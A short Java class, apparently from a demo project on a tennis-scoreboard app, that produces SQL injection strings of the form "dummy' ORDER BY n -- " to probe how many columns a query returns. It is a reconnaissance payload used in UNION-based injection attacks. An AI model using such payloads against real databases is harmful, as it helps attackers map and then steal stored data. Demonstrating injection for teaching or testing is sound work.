package io.tennis_scoreboard.demo.payload;

/**
 * Формирует "полезную нагрузку" для определения количества столбцов через ORDER BY.
 */
public class OrderByInjectionPayload implements InjectionPayload {

    private final int columnNumber;

    public OrderByInjectionPayload(int columnNumber) {
        this.columnNumber = columnNumber;
    }

    /**
     * @return Готовая строка для инъекции, например: ' ORDER BY 3 --
     */
    @Override
    public String get() {
        return String.format("dummy' ORDER BY %d -- ", columnNumber);
    }
}
